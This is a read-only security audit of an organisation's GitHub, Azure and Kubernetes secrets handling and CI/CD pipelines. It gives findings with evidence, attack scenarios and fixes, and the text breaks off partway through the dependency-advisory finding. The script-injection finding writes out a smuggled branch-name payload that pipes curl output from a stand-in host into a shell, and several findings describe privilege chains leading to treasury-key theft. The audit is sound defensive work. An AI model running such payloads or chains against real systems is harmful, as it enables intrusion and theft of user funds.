# Secrets, Identity, Supply Chain and CI/CD audit (IAM-, SCM-)
Auditor: supply-chain specialist, 2026-10-27. Strictly read-only. Snapshots: st @894447ef3, fe @96fd1238a, ops @c97869e22 (paths below are relative to each snapshot root; st = solana-terminal, fe = trenchers_fe, ops = trenchers-ops repo, GitHub name TrenchersAI/ops-TrenchetsAI).
No secret values printed. One attempt to compare leaked-file values against the live Secret by hash was DENIED by the permission classifier and was not retried (see IAM-003).

Summary: 6 High, 9 Medium, 7 Low, 1 Informational (23 findings).

---
### IAM-001  Repo-level deploy credentials readable by any pushed branch (cleanup of phase-3 never finished)
- Class: CONFIRMED-MISCONFIG
- Severity: High   Confidence: High (exposure confirmed; validity of the old kubeconfig NOT tested)
- Affected: GitHub TrenchersAI/solana-terminal Actions secrets; TrenchersAI/trenchers_fe; TrenchersAI/ops-TrenchetsAI
- Evidence: `gh api repos/TrenchersAI/solana-terminal/actions/secrets` lists REPO-level `KUBECONFIG_FRANKFURT` (updated 2026-06-16), `KUBECONFIG_STAGING` (06-14), `KUBECONFIG_TESTING` (09-04), `AZURE_SOPS_CLIENT_ID/SECRET/TENANT_ID` (06-17), `CLOUDFLARE_API_TOKEN` (06-08), `GRAFANA_ADMIN_PASSWORD` (06-19). Environment `production` holds only KUBECONFIG_FRANKFURT + GRAFANA_ADMIN_PASSWORD (10-21) and NO AZURE_SOPS_* (`.../environments/production/secrets`). architect/ci-deploy-environments.md: "Azure SPs -> env secrets: pending", "Delete repo-level copies: (blank)", and states the repo-level KUBECONFIG_FRANKFURT was "the shared admin client certificate ... any pushed branch could read". The repo-level AZURE_SOPS_* is the SP `trenchers-cli`, "Contributor on the whole subscription plus Crypto Officer on both vaults" (same doc; confirmed live, IAM-006). Same pattern in fe (VERCEL_TOKEN 09-21, CLAUDE_CODE_OAUTH_TOKEN, LINEAR_API_KEY, CLOUDFLARE_API_TOKEN, AZURE_STATIC_WEB_APPS_API_TOKEN) and ops (~58 repo-level secrets incl. KUBECONFIG_B64, AZURE_CLIENT_SECRET, SECRETS_MASTER_KEY, OPS_MCP_PLATFORM_DB_URL_PRODUCTION, EC2_SSH_KEY). Rulesets protect only main/dev, so any writer can push a new branch containing a workflow that reads `${{ secrets.* }}` with no environment gate.
- Missing property: least-privilege secret scoping; the main-only Environment protection is bypassed by repo-level copies.
- Attack scenario: a compromised or malicious collaborator (11 on st: 5 admin, 4 maintain; write+ on fe/ops; 2FA not enforced, IAM-002) pushes `ci/x` with `on: push` and exfiltrates trenchers-cli SP creds -> Contributor on the whole subscription (AKS, Key Vaults, storage) and Crypto Officer on franktrench-prod-kv/trenchers-stag-kv -> unwrap sops-prod -> every prod secret. The doc itself records that agent branches `ci/wallet-tracker-parity*` already did this once for SOPS.
- Impact: full cloud + prod-secret compromise (C/I/A, treasury seed, user funds).
- Exploitability conditions: write access to the repo (no fork route: repo private, allow_forking=false). Old KUBECONFIG_FRANKFURT: exploitable only if that admin client cert is still valid (not tested; if unrevoked it is cluster-admin).
- Validation: listed secret names/dates via GET; did not read values or test them. Safe test: owner runs `kubectl --kubeconfig <old> auth can-i '*' '*'` from a throwaway shell, and checks AKS cert expiry.
- Existing controls: production/wallet-tracker-ops environments restrict to `main` (branch policy confirmed: `main`); deploy jobs use env-level kubeconfig. Insufficient because repo-level copies remain and AZURE_SOPS_* has no env copy.
- Remediation (do not implement): run `ci-phase3.sh sops` then `cleanup`; delete repo-level KUBECONFIG_FRANKFURT/STAGING, AZURE_SOPS_*, CLOUDFLARE_API_TOKEN; revoke/rotate the old admin cert (AKS `az aks rotate-certs` or switch to AAD-only) and trenchers-cli secret; require ruleset on branch creation or restrict workflows via org policy; move to OIDC federation.
- Regression test: `gh api repos/.../actions/secrets` returns no cluster/cloud creds; a test branch workflow reading them gets empty values.
- References: CWE-522, CWE-250; GitHub "Security hardening for Actions"; OWASP CICD-SEC-2/6.
- Related: IAM-002, IAM-006, SCM-001, SCM-002

### IAM-002  GitHub org does not require 2FA; secret scanning / push protection disabled everywhere
- Class: CONFIRMED-MISCONFIG
- Severity: High   Confidence: High
- Affected: org TrenchersAI (Enterprise plan, 13 members, 5 org owners: anand91735, h-wal, k8-stack, shri-prakhar, trenchers-admin); all three repos
- Evidence: `gh api orgs/TrenchersAI` -> `two_factor_requirement_enabled:false`, `members_can_create_repositories:true`, `web_commit_signoff_required:false`. `gh api repos/.../` security_and_analysis: `secret_scanning`, `secret_scanning_push_protection`, `code_security` all "disabled" on st, fe and ops; dependabot_security_updates disabled on ops. `gh auth status` shows a second configured account `trenchers-admin` with an invalid token. Org Actions: `allowed_actions: all`, `sha_pinning_required:false`.
- Missing property: strong authentication for identities that can read all CI secrets and push to deploy branches.
- Attack scenario: phished/credential-stuffed collaborator without 2FA -> IAM-001/SCM-001 chain.
- Impact: see IAM-001. Also the Aug-2026 `.env.frankfurt` commit would have been blocked by push protection.
- Exploitability conditions: attacker needs one member account; whether individual members have 2FA enabled is unknown (`gh api orgs/TrenchersAI/members?filter=2fa_disabled` needs org-owner token; not run).
- Validation: GET only. Open: enumerate 2fa_disabled members.
- Existing controls: private repos, allow_forking=false, default_repository_permission=none.
- Remediation: enforce 2FA (org setting), enable secret scanning + push protection (Enterprise), restrict repo creation, require SHA pinning.
- Regression test: org API shows two_factor_requirement_enabled true; test push of a dummy token is rejected.
- References: CWE-308, CWE-798; OWASP CICD-SEC-2.
- Related: IAM-001, IAM-003

### IAM-003  Aug-2026 production secret leak still in git history; rotation of the most dangerous keys is unevidenced
- Class: CONFIRMED-VULN (history exposure) / PLAUSIBLE-NEEDS-VALIDATION (rotation state)
- Severity: High (Critical if treasury/keystore/JWT/Privy still unrotated)   Confidence: High on exposure, Low on rotation
- Affected: solana-terminal git history (commit 56ba75b9d "feat:add changes in env", 2026-06-17, removed by 929e45902 "security(C1)")
- Evidence: `git cat-file -e 56ba75b9d:.env.frankfurt` succeeds (file exists in history; commit reachable from many remote branches e.g. analytics/*, anand/*). Key NAMES in that file: ALCHEMY_GRPC_X_TOKEN, ANTHROPIC_API_KEY, BIRDEYE_API_KEY, BOT_KEYSTORE_MASTER_KEY, CLICKHOUSE_PASSWORD, DATABASE_URL, GRPC_X_TOKEN, JUPITER_API_KEY, JWT_SECRET, POSTGRES_PASSWORD, PRIVY_APP_SECRET, PRIVY_VERIFICATION_KEY, PUMPPORTAL_API_KEY, REDIS_URL, RPC_URL, TREASURY_MASTER_SEED (+ADMIN_USER_IDS, CLICKHOUSE_*). Current prod Secret still uses the same names (k8s/frankfurt/secrets/secrets.enc.yaml: JWT_SECRET, PRIVY_APP_SECRET, BOT_KEYSTORE_MASTER_KEY, TREASURY_MASTER_SEED, CLICKHOUSE_PASSWORD, JUPITER_API_KEY...).
 Rotation evidence in `git log` of secrets.enc.yaml: ANTHROPIC_API_KEY rotated 2026-09-03; TWITTERAPI_IO_KEY 08-25; DATABASE_URL pointed at new Supabase project 2026-10-22 (org migration, so the leaked DB URL is likely dead). NO commit/doc shows rotation of JWT_SECRET, PRIVY_APP_SECRET, BOT_KEYSTORE_MASTER_KEY, TREASURY_MASTER_SEED, CLICKHOUSE_PASSWORD, REDIS_URL, JUPITER_API_KEY. Prior reports (.superstack/security-reports/*-2026-08-2x.md) state "Rotation status ... NOT VERIFIED". deploy/SECRETS.md says rotating the seed/keystore needs a re-wrap runbook (dangerous), a reason it may have been skipped.
 Value comparison (hash of leaked vs live Secret) was attempted and DENIED by the auto-mode classifier; not retried.
- Missing property: revocation of exposed credentials; history purge.
- Attack scenario: any current/former collaborator or anyone with a clone/CI cache from June-Aug 2026 reads the old file; if values unchanged: forge sessions (JWT_SECRET), derive treasury/bot keys (TREASURY_MASTER_SEED, BOT_KEYSTORE_MASTER_KEY decrypts stored wallet keys), call Privy as the app.
- Impact: potentially total custody compromise.
- Exploitability: requires repo read access at any time since 06-17 (clones persist) and unchanged values.
- Validation: owner-run safe test: compute sha256 of each leaked value vs `kubectl get secret trenchers-secrets` value locally, print only SAME/DIFFERENT per key name.
- Existing controls: repo private; file untracked and .env* gitignored; gate-check greps for literal assignments in crates/*/src.
- Remediation: rotate every unchanged key (JWT_SECRET forces re-login; seed/keystore via vault-rotation runbook), then purge with git-filter-repo and invalidate clones; enable push protection.
- Regression test: hash comparison above shows DIFFERENT for all; `git log --all -- .env.frankfurt` empty after purge.
- References: CWE-540, CWE-798; OWASP A02.
- Related: IAM-002, IAM-004, IAM-007

### IAM-004  One shared Secret with the crown jewels is injected (envFrom) into internet-facing services
- Class: CONFIRMED-MISCONFIG
- Severity: High   Confidence: High
- Affected: ns trenchers: st-indexerd (public LB), st-ws-server (public LB), st-api (public LB), st-botd, st-ai, alt-fleetd; Secret `trenchers-secrets`
- Evidence: live `kubectl get deploy,sts -n trenchers -o json`: envFrom secretRef `trenchers-secrets` on alt-fleetd, st-ai, st-api, st-botd, st-indexerd, st-ws-server (labd, mcpd, wallet-tracker use none: they were split correctly). k8s/frankfurt/apps/st-indexerd.yaml:103, st-ws-server.yaml:156 etc. Key names in k8s/frankfurt/secrets/secrets.enc.yaml (single blob): TREASURY_MASTER_SEED, BOT_KEYSTORE_MASTER_KEY, TREASURY_OPS_PAYER_KEYPAIR, RAKEBACK_PAYOUT_KEYPAIR, PRIVY_APP_SECRET, PRIVY_AUTHORIZATION_KEY, JWT_SECRET, DATABASE_URL/MIGRATION_DATABASE_URL, CLICKHOUSE_PASSWORD, ANTHROPIC/AZURE_OPENAI/FIREWORKS/FIRECRAWL/X_API keys, MCP_GATEWAY_TOKEN, WT_CH_*_PASSWORD, CH_BACKUP_API_PASSWORD. A per-workload split exists (st-indexerd-secrets.enc.yaml has ST_IMAGE_STORE_SAS, INDEXER_ADMIN_TOKEN) but the main blob still goes to all. All these pods run as root with default SA (lead fact).
- Missing property: least privilege / compartmentalization of secrets.
- Attack scenario: any RCE/SSRF-to-env/memory disclosure/debug route in the least-hardened public service (indexerd, ws-server) yields treasury seed + keystore master + DB superuser creds.
- Impact: converts a single-service bug into custody compromise.
- Exploitability: needs a bug in any of 6 services; none asserted here.
- Validation: live manifest read; did not exec into pods.
- Existing controls: none at pod level (no netpol, root, no seccomp); SOPS protects at rest only.
- Remediation: per-service Secrets (indexerd/ws-server need no treasury/keystore/Privy secret); move signing keys to st-api/st-botd only; ideally an HSM/KMS-backed signer.
- Regression test: `kubectl exec ... env` in indexerd/ws-server lists none of TREASURY_*/BOT_KEYSTORE_*/PRIVY_*.
- References: CWE-269, CWE-653; OWASP A04.
- Related: IAM-003, SCM-007

### IAM-005  Developer-laptop credential sprawl (blast radius of one laptop compromise)
- Class: CONFIRMED-MISCONFIG
- Severity: Medium   Confidence: High (existence/scope; values not read)
- Affected: /home/anand (audit workstation)
- Evidence (names, perms, dates only): ~/.bashrc:145,148,151-154,166 export CF_API_TOKEN, VERCEL_TOKEN, AZURE_CLIENT_ID/SECRET/TENANT_ID/SUBSCRIPTION_ID, GODADDY_TOKEN in plaintext and live in the environment; ~/.cloudflare-token (2026-04-27) and ~/.cloudflare.env (05-01) older CF credentials (memory says to revoke); ~/.kube/config (09-08) has contexts `franktrench-production-admin` (clusterAdmin, CURRENT context) plus AWS EKS libra-production/staging; ~/.aws/{config,credentials} (10-07); ~/.ssh: ops-trenchers-azure, ops-trenchers-aws.pem, devforces-key.pem, id_rsa, id_ed25519*, autofix-vm, openvpn-us-east-1; ~/.docker/config.json (0644, auths: ghcr.io, ECR 509624333142, Docker Hub, credsStore=desktop); `gh` keyring: k8-stack with scopes admin:org,gist,repo,workflow (org owner) + dead trenchers-admin; `az` signed in as another person (harsh@trenchers.ai, Contributor on subscription). The env SP is `trenchers-cli` (az role assignment list: Contributor on subscription; Key Vault Crypto Officer on franktrench-prod-kv and trenchers-stag-kv; secret valid 2026-06-07 -> 2027-06-07). 24 `.env*` files under ~/TrenchersAI incl. solana-terminal/.env (gitignored) across ~70 worktrees.
- Missing property: credential isolation / short-lived creds.
- Attack scenario: malware or a malicious dependency/agent on the laptop reads env + ~/.bashrc and gains subscription Contributor, prod cluster-admin, org-owner GitHub, Cloudflare and Vercel tokens.
- Impact: full platform takeover from one host.
- Validation: stat/ls and `az role assignment list` (read) only.
- Existing controls: 0600 on kubeconfig/ssh keys.
- Remediation: use `az login` user sessions/PIM instead of SP secret in shell rc; remove tokens from ~/.bashrc; revoke old CF tokens; switch kube to short-lived AAD exec plugin; fix ~/.docker/config.json perms; separate agent sandbox without these creds.
- Regression test: `env | grep -E 'AZURE_CLIENT_SECRET|CF_API_TOKEN'` empty in agent shells.
- References: CWE-522; MITRE T1552.
- Related: IAM-001, IAM-006

### IAM-006  One over-privileged shared SP (`trenchers-cli`) and many standing third-party credentials with no rotation record
- Class: CONFIRMED-MISCONFIG
- Severity: Medium   Confidence: Medium
- Affected: Azure SP trenchers-cli; GitHub secrets; ops box .env
- Evidence: SP roles above (Contributor at subscription scope; Crypto Officer on both vaults) used simultaneously by GitHub (repo AZURE_SOPS_*), the laptop (.bashrc) and per docs the CLI; deploy-frankfurt.yml header says a separate `gh-actions-sops-prod` (Crypto User, prod KV only) is the intended identity but is not what the repo secrets hold today. Rotation ages from GitHub `updated_at`: st AZURE_SOPS_* 06-17, CF token 06-08, KUBECONFIG_* 06-14/16 (>4 months, never rotated); ops: AZURE_CLIENT_SECRET, AUTH_SECRET, SECRETS_MASTER_KEY, POSTGRES_PASSWORD, DATABASE_URL all 06-22; OPS_SERVICE_TOKEN* 06-30; OPENAI 08-07; LINEAR 08-08; HELIUS 07-19; KUBECONFIG_B64 09-07; LANES_GITHUB_TOKEN 09-30. fe: VITE_* 06-13, AZURE_STATIC_WEB_APPS_API_TOKEN 06-08 (service likely unused). Ops MCP `secrets_scopes`: console scopes hold 0 secrets (api-keys 6) so no rotation data is available there; the `trenchers-ops-ro` MCP failed auth (401), `secrets_list` gave nothing to report.
 Third-party inventory (where stored / blast radius): Helius (prod Secret HELIUS_API_KEY + ops repo; FE bundle had keyed RPC per Aug report) RPC credit burn / WS firehose; Privy (PRIVY_APP_SECRET + AUTHORIZATION_KEY: wallet signing authority); Jupiter/Astralane/DFlow (trade API); Anthropic/OpenAI/Azure Foundry/Fireworks (spend); Resend/SMTP (email spoof); Slack bot+webhooks; Linear (issue write); PostHog personal key; Mixpanel token; Cloudflare token (DNS/WAF; repo-level in 2 repos + laptop); GoDaddy (domain takeover); Vercel token (deploy FE prod; in fe repo secrets + laptop); Supabase service keys (RLS-less DB).
- Missing property: separation of duties, rotation schedule, owner per credential.
- Remediation: split SPs by function (SOPS decrypt = Crypto User on one vault; infra = PIM-gated); 90-day rotation calendar; OIDC federation for Azure/Vercel.
- Regression test: `az role assignment list --assignee <sp>` shows no subscription-scope Contributor.
- References: CWE-269, CWE-324; CIS Azure 1.x.
- Related: IAM-001, IAM-005

### IAM-007  Other secrets-in-history and committed artifacts
- Class: CONFIRMED-MISCONFIG (history) / REJECTED (current tree)
- Severity: Low   Confidence: Medium
- Affected: st history; fe history; st tree
- Evidence: `.envrc.local` was committed (29729bd41 2026-04-22, 4e06caca4) with names SOLANA_RPC_URL, HELIUS_API_KEY, HELIUS_RPC_URL, JUPITER_API_KEY, JITO_BLOCK_ENGINE_URL, BIRDEYE_API_KEY, DATABASE_URL (values not read; April-era keys, state unknown). fe `.env.production`/`.env.development` committed in history until 8a2d94b33/6441313e5 (2026-06-10) with VITE_ACCESS_CODE, VITE_SOLANA_RPC_URL, VITE_PRIVY_APP_ID, VITE_API_BASE_URL... (VITE_* are shipped in the public bundle by design, but VITE_SOLANA_RPC_URL carried a keyed Helius URL per Aug report). st `dump.rdb` (tracked on main, 218 bytes, added 3862a0d33 2026-05-01) is NOT empty: valid REDIS0013 header with one rate-limit key `rl:user:<uuid>:bot_create` (a user UUID + timestamp) -> minor PII/id leak, no secrets. `image_cache/i8KT...pump.bin/.ct` tracked (token image blobs, public data). Keypair-array grep (`\[(\d+,){63}\d+\]`) over st/fe/ops snapshots: no matches. Credentialed-URL grep: only test fixtures and dev docker-compose postgres password (st/docker/docker-compose.yml:76 local dev). `privy_auth.rs:178 TEST_PRIVATE_PKCS8_PEM` is a test-only EC key (in `mod tests`-style const, verified not the prod verification key by design: prod uses env PRIVY_VERIFICATION_KEY). ops/slack-standup-bot README DATABASE_URL is a placeholder. No Helius/Anthropic/GitHub/Slack/AWS token patterns in any snapshot tree.
- Missing property: history hygiene. Remediation: purge with IAM-003; rotate April Helius/Jupiter/Birdeye keys if still active; remove dump.rdb from tree. Regression: gitleaks over full history clean.
- Related: IAM-003

---
### SCM-001  ops control plane: main unprotected, push = production deploy with all secrets, repo-level credentials
- Class: CONFIRMED-MISCONFIG
- Severity: High   Confidence: High
- Affected: TrenchersAI/ops-TrenchetsAI `.github/workflows/deploy.yml:9-12,68-140`
- Evidence: `gh api repos/.../ops-TrenchetsAI/branches/main/protection` -> 404 "Branch not protected"; `rulesets` empty; no environments. deploy.yml `on: push: branches:[main]` builds, scp's compose file and runs `appleboy/ssh-action@v1.2.0` that writes a plaintext `/opt/ops/.env` on the box containing KUBECONFIG_B64, AZURE_CLIENT_SECRET, SECRETS_MASTER_KEY, DATABASE_URL, OPS_MCP_PLATFORM_DB_URL_PRODUCTION, OPS_MCP_CLICKHOUSE_PASSWORD, OPS_SERVICE_TOKEN_PRODUCTION, SLACK_BOT_TOKEN, LANES_GITHUB_TOKEN etc. (deploy.yml:120-190). Collaborators: 5 admin, 4 maintain, 1 read.
- Missing property: change control on the highest-privilege system (ops MCP can read prod DB, ClickHouse, k8s, set flags/live trading).
- Attack scenario: any maintainer (or stolen token) pushes to main, no review: arbitrary code runs in the ops container with prod kubeconfig + DB creds; or edits the workflow to exfil all 58 secrets.
- Impact: production-wide compromise, unaudited.
- Validation: GET only.
- Existing controls: private repo; CI test job. None blocking.
- Remediation: ruleset on main (PR, 1-2 approvals, code owners, required checks, no bypass), move secrets to a `production` environment restricted to main with reviewers, SHA-pin ssh/scp actions, scope KUBECONFIG_B64 to a least-privilege SA.
- Regression test: direct `git push origin main` rejected for a maintainer.
- References: CWE-284; OWASP CICD-SEC-1/5.
- Related: IAM-001, SCM-005, SCM-009

### SCM-002  Prod deploy path (st): sound main-only gating, but review gate is thin and admin SA is cluster-admin
- Class: CONFIRMED-MISCONFIG (partial) 
- Severity: Medium   Confidence: High
- Affected: st `deploy-frankfurt.yml`, ruleset protect-main (id 17662913), SA ci-deployers/gh-deploy-prod
- Evidence: deploy-frankfurt.yml:43-44 `on: workflow_dispatch` only (no push; comment 28-41 explains). `deploy`/`deploy-monitoring` jobs use `environment: production` (lines 578, 1526) whose branch policy = `main` only; no required reviewers (protection_rules: branch_policy only). The `build` job (line 81-) has NO environment and `packages: write`, so a dispatch from ANY branch builds and pushes images to ghcr.io/trenchersai/solana-terminal/*:<sha> (and `:latest` per header comment) - only the deploy job is blocked. Live: `clusterrolebinding gh-deploy-prod -> cluster-admin` subject ci-deployers/gh-deploy-prod (created 2026-10-21), confirming ci-deployer.yaml. protect-main: required_approving_review_count 1 (CODEOWNERS comment claims 2), require_code_owner_review true, dismiss_stale true, required checks only `flow-guard` + `gate-check`, `required_review_thread_resolution:false`, `strict_required_status_checks_policy:false`, bypass actors = 2 users `always`, legacy branch protection `enforce_admins:false`. Greptile-gate is not a required check on st main. Anyone with a PR approved by one of 3 code owners (CODEOWNERS: anand9125, shri-prakhar, h-wal) can reach main; dispatch rights = write role (all 9 write+ users) once code is on main.
- Missing property: independent approval of prod deploy; least-privilege deploy identity.
- Attack scenario: malicious code merged with a single approval (or via bypass actor) then dispatched: runs with cluster-admin token + SOPS decryption. Separately a feature-branch dispatch can push attacker-built images into the prod registry namespace (cannot deploy them, but a later `kubectl set image` by any admin could).
- Impact: Medium (requires insider/approval compromise).
- Existing controls: main-only environment; soak gate; SA token revocable (documented); migration guard.
- Remediation: required reviewers on `production`; narrow the SA to named verbs/namespaces; require 2 approvals; put `environment` on build job or forbid non-main dispatch (`if: github.ref=='refs/heads/main'`); remove bypass actors.
- Regression test: dispatch from a feature branch fails at the first job.
- References: OWASP CICD-SEC-1/4; CWE-250.
- Related: IAM-001, SCM-006

### SCM-003  fe: no required status checks, 5 permanent bypass actors, repo-level VERCEL_TOKEN; main merge = production deploy
- Class: CONFIRMED-MISCONFIG
- Severity: Medium   Confidence: High
- Affected: trenchers_fe ruleset 17601195 `protect-dev-main-prod`; `.github/workflows/vercel-deploy.yml`
- Evidence: ruleset rules = deletion, non_fast_forward, pull_request (1 approval, code-owner review = @roni-uxeng only per .github/CODEOWNERS) - NO required_status_checks (ci.yml, greptile-gate, promotion-guard not enforced), `dismiss_stale_reviews_on_push:false`, bypass_actors 5 users `always`. vercel-deploy.yml:11-15 deploys on push to main/dev using repo secret VERCEL_TOKEN (team token; bypasses Vercel seat check by design, header lines 1-9). Collaborators incl. roni-uxeng (write) as sole code owner: single point of review; stale approvals survive new pushes.
- Missing property: enforced CI + re-review on change before production frontend ships (wallet-connected SPA: a malicious bundle can drain users).
- Attack scenario: reviewer approves a benign commit, author pushes a malicious follow-up (approval not dismissed), merges; no CI gate; FE served from beta.trenchers.ai within minutes.
- Impact: client-side supply-chain compromise of all users (wallet signing prompts, JWT theft from localStorage).
- Existing controls: 1 code-owner approval; CSP report-only; greptile gate (advisory).
- Remediation: required checks (ci, gate), dismiss stale reviews, 2nd code owner, remove bypass, Vercel env-scoped deploy token (preferably OIDC), SRI/CSP enforce.
- Regression test: PR with red CI cannot merge; push after approval re-blocks.
- References: OWASP CICD-SEC-1; CWE-1357.
- Related: IAM-001, SCM-016

### SCM-004  Script injection in fe promotion-guard (`github.head_ref` interpolated into `run:`)
- Class: CONFIRMED-VULN
- Severity: Low   Confidence: High
- Affected: fe `.github/workflows/promotion-guard.yml:15-16`
- Evidence: `head="${{ github.head_ref }}"` inside `run:`; branch names may contain `"`, `$`, `(`, `;`, backticks. Runs on `trenchers-arm64-k8s` (ARC pod, `permissions: {}`, no secrets).
- Missing property: input sanitization (pass via env).
- Attack scenario: writer pushes branch `a";curl${IFS}evil|sh;"` and opens PR to main -> command execution in an ARC runner pod (privileged dind sidecar can reach node IMDS per architect/ci-runners-arc.md "Security notes": kubelet identity = AcrPull only).
- Impact: runner-pod code exec only; writers can already run arbitrary workflow code on a PR branch, so marginal. Low.
- Validation: static read; not exploited.
- Remediation: `env: HEAD: ${{ github.head_ref }}` and use "$HEAD". st main-flow-guard.yml:63 and regression-test-guard.yml:90 already do this correctly (verified: all other github.event.* uses in st/fe/ops pass through `env:`).
- Regression test: branch named with metacharacters passes/fails cleanly without execution.
- References: CWE-78; GitHub script-injection guidance.

### SCM-005  Third-party actions pinned to mutable tags, incl. one that holds ALL ops secrets and SSH key
- Class: CONFIRMED-MISCONFIG
- Severity: Medium   Confidence: High
- Affected: ops deploy.yml:58,71,274,289 `appleboy/scp-action@v0.1.7`, `appleboy/ssh-action@v1.2.0`, `docker/*@v3/v6`, `actions/checkout@v4`; st ci.yml `actions/checkout@v4`, `dtolnay/rust-toolchain@stable`, `Swatinem/rust-cache@v2`, `astral-sh/setup-uv@v5`, build-images.yml:56 `actions/checkout@v4`; fe ci.yml `actions/checkout@v7`, `pnpm/action-setup@v6`
- Evidence: line refs above. Good: all credential-bearing st deploy workflows are SHA-pinned (deploy-frankfurt/staging/ft-*: checkout, setup-kubectl, docker/*; comment "pinned: this job decodes a cluster kubeconfig"), fe claude-review-autofix + greptile-gate SHA-pinned. Org/repo `sha_pinning_required:false`. Also `rui314/setup-mold@339e96b` pinned to main-branch commit.
- Missing property: immutable dependency pinning for jobs holding secrets. A compromised tag of appleboy/ssh-action exfiltrates EC2_SSH_KEY and the full .env (cf. tj-actions/changed-files 2025).
- Impact: secret theft -> SCM-001 impact. Remediation: pin by SHA, enable sha_pinning_required, dependabot github-actions (already weekly for st/fe; absent for ops). Regression: policy check fails on non-SHA `uses`.
- References: CWE-829; OWASP CICD-SEC-3.

### SCM-006  No image signing, attestation or SBOM; `:latest` pushed; GHCR visibility not confirmed
- Class: CONFIRMED-MISCONFIG
- Severity: Medium   Confidence: Medium
- Affected: st build/deploy workflows, ops deploy.yml:44
- Evidence: grep for cosign/syft/sbom/attest in st .github/workflows and scripts: none; `provenance: false` set deliberately (cache exporter reasons, build-images.yml:69, ops deploy.yml:48). deploy-frankfurt.yml header "(:latest + :sha)"; ops pushes `:latest` and `:${{github.sha}}`. Positive: live prod deployments reference immutable `:<40-hex sha>` tags (e.g. st-api:8cd98cfdb..., kubectl get deploy), not :latest; image existence is verified with `imagetools inspect` before rollout. No admission policy verifies signatures. GHCR package visibility: `gh api orgs/TrenchersAI/packages` -> 403 (token lacks read:packages); I did not make anonymous registry requests.
- Missing property: provenance/integrity verification between build and cluster; anyone with `packages: write` (any branch build job, SCM-002) can overwrite a tag.
- Remediation: cosign keyless sign + verify via Kyverno/Gatekeeper; use immutable digests in manifests; publish SBOM; separate registry namespace for non-main builds.
- Regression: unsigned image rejected at admission. References: SLSA L2; CWE-494.
- Open: confirm package visibility (see Open questions).

### SCM-007  Dockerfiles: unpinned bases, root user, unpinned tooling, extra binaries/tools in runtime
- Class: CONFIRMED-MISCONFIG
- Severity: Medium   Confidence: High
- Affected: st docker/Dockerfile:49,119-120; docker/Dockerfile.api:2,18-19; Dockerfile.ws-server; crates/st-ai/Dockerfile, st-support/Dockerfile; ops/Dockerfile:5,25-43; ops/slack-standup-bot/Dockerfile
- Evidence: `FROM rust:slim-bookworm`, `debian:bookworm-slim`, `node:22-slim`, `python:3.11-slim`, `ghcr.io/astral-sh/uv:python3.12-bookworm-slim` - tags only, no @sha256 digests. No `USER` instruction in any Dockerfile (grep), so images run as root unless the manifest overrides: live check shows st-api, st-ws-server, st-indexerd, st-botd, st-ai, alt-fleetd have NO securityContext (root, writable FS, default caps) while st-labd, st-mcpd, st-wallet-tracker, rt-canary, venue-idl-watch set runAsUser 65534 / drop ALL / readOnlyRootFilesystem (good, proves it is workable). `cargo install cargo-chef --locked` (Dockerfile:56) unpinned crate version. Runtime base installs `curl`; the st-api image also ships treasury_sweep, reclaim_token_rent, alt_fleetd and backfill binaries (Dockerfile:129-134). No HEALTHCHECK (K8s probes used). Secrets: no ARG/ENV secrets; st .dockerignore excludes .env*, .git, scripts; ops .dockerignore excludes .env*. ops image runs `pnpm exec prisma migrate deploy && next start` as root at start (Dockerfile:43) and ships full node_modules incl. devDeps, src and scripts.
- Missing property: reproducible, minimal, non-root images. Impact: larger post-exploit surface; tag drift. Remediation: digest-pin (dependabot docker ecosystem), add `USER 65534`, distroless/chiseled runtime, drop curl, split admin binaries, pin cargo-chef.
- Regression: `kubectl get deploy -o jsonpath` shows runAsNonRoot for all st-*. References: CIS Docker 4.1/4.2; CWE-250.
- Related: IAM-004

### SCM-008  Rust dependency advisories (Cargo.lock) and weak audit cadence
- Class: DEFENSE-IN-DEPTH (no advisory confirmed reachable on a network-facing path)
- Severity: Medium   Confidence: Medium
- Affected: st Cargo.lock (1009 packages, 976 registry crates); tools/fee-backfill-tap/Cargo.lock
- Evidence: OSV querybatch (crates.io) -> 61 advisory ids (output kept in scratchpad only). Highest signal (crate version -> fix; dependency chain via lock graph):
 - jsonwebtoken 9.3.1 GHSA-h395-gr6q-cpjc/CVE-2026-25537 (malformed nbf/exp type treated as absent) -> fix 10.3.0. Used in st-users (jwt.rs:245 HS256 `Validation::new`, privy_auth.rs:91 ES256). NOT exploitable: attacker cannot mint tokens with valid signatures; exp is a required typed claim (jwt.rs:59), Privy path requires exp/iss/aud/sub. Defense-in-depth upgrade.
 - rustls 0.23.40 (RUSTSEC-2026-0285/0346/0348/0349) fix 0.23.46; rustls-webpki 0.103.13 (RUSTSEC-2026-0382) fix 0.103.16; webpki-roots 1.0.7 (0381): outbound TLS client side (reqwest/sqlx/lettre/clickhouse); the emSign distrust and downgrade items need a hostile/compromised peer.
 - h2 0.4.14 RUSTSEC-2026-0258 (empty DATA frame DoS) fix 0.4.16 via tonic (Helius/LaserStream gRPC client, outbound only); quinn-proto 0.11.14 (GHSA-4w2j... HIGH, +4 more) via reqwest->quinn; reqwest 0.12 is configured `rustls-tls`, no http3, so quinn is probably not compiled (needs `cargo tree -i quinn-proto` to confirm, not run).
 - zstd/zstd-safe 0.13.3/7.2.4 (15 RUSTSEC-2026-039x-040x memory-safety) via tonic compression (decoding data from the gRPC provider); tokio 1.52.3 RUSTSEC-2026-0386 (AsyncFd I/O safety); anyhow 1.0.102 0190; event-listener 5.4.1 via moka; crypto-bigint 0.5.5 via p256; ctutils 0.4.2; serde_with 3.20.0.
 - zip 3.0.0 (RUSTSEC-2026-0367/8/9 symlink/SUID extraction) via utoipa-swagger-ui build-time download: build-time only.
 - rsa 0.9.10 (Marvin, no fix) via sqlx-mysql: lock artifact, mysql feature not enabled (workspace sqlx features: postgres only).
 - protobuf 2.28.0 RUSTSEC-2024-0437 via prometheus (st-ws): used to encode metrics; untrusted protobuf parsing not on a request path.
 - Unmaintained: atty, derivative, paste, number_prefix, rustls-pemfile, bincode 1.3.3 (also direct dep of st-api), libsecp256k1 (via solana-sdk), plus ed25519-dalek 1.0.1 / curve25519-dalek 3.2.0 / borsh 0.10.4 (solana-sdk transitive, upstream-locked).
 Duplicates: axum 0.7.9+0.8.9, reqwest 0.12.28+0.13.4, tungstenite 0.26.2+0.29.0, rand 0.7.3/0.8.6/0.9.4/0.10.3, curve25519-dalek 3.2.0+4.1.3; single openssl/ring/rustls. Dependabot open alerts (GET): 93 total (3 critical, 21 high; Rust high: quinn-proto, plus fee-backfill-tap openssl/rustls-webpki/aws-smithy-json).
